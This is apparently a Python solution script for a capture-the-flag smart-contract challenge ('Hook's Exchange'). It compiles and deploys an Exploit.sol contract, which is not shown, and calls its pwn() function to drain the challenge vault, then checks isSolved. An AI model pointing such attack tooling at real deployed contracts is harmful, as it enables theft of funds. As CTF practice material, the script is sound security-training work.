#!/usr/bin/env python3
"""Hook's Exchange (niteCTF 2026): deploy Exploit.sol and drain the vault.

  RPC_URL=... PRIVKEY=... SETUP=... python3 deploy.py

The launcher gives all three values. Needs web3 and py-solc-x.
"""
import os
from pathlib import Path

import solcx
from web3 import Web3

VERSION = "0.8.28"
SOURCE = Path(__file__).with_name("Exploit.sol").read_text()

if VERSION not in map(str, solcx.get_installed_solc_versions()):
    solcx.install_solc(VERSION)
compiled = solcx.compile_source(SOURCE, output_values=["abi", "bin"], solc_version=VERSION, optimize=True)
artifact = compiled["<stdin>:Exploit"]

w3 = Web3(Web3.HTTPProvider(os.environ["RPC_URL"]))
account = w3.eth.account.from_key(os.environ["PRIVKEY"])
setup_address = Web3.to_checksum_address(os.environ["SETUP"])


def send(call):
    tx = call.build_transaction({
        "from": account.address,
        "nonce": w3.eth.get_transaction_count(account.address),
        "gas": 6_000_000,
    })
    tx_hash = w3.eth.send_raw_transaction(account.sign_transaction(tx).raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=180)
    assert receipt.status == 1, "transaction reverted"
    return receipt


deployed = send(w3.eth.contract(abi=artifact["abi"], bytecode=artifact["bin"]).constructor())
exploit = w3.eth.contract(address=deployed.contractAddress, abi=artifact["abi"])
send(exploit.functions.pwn(setup_address))

is_solved = [{"name": "isSolved", "type": "function", "stateMutability": "view",
              "inputs": [], "outputs": [{"type": "bool"}]}]
print("isSolved:", w3.eth.contract(address=setup_address, abi=is_solved).functions.isSolved().call())
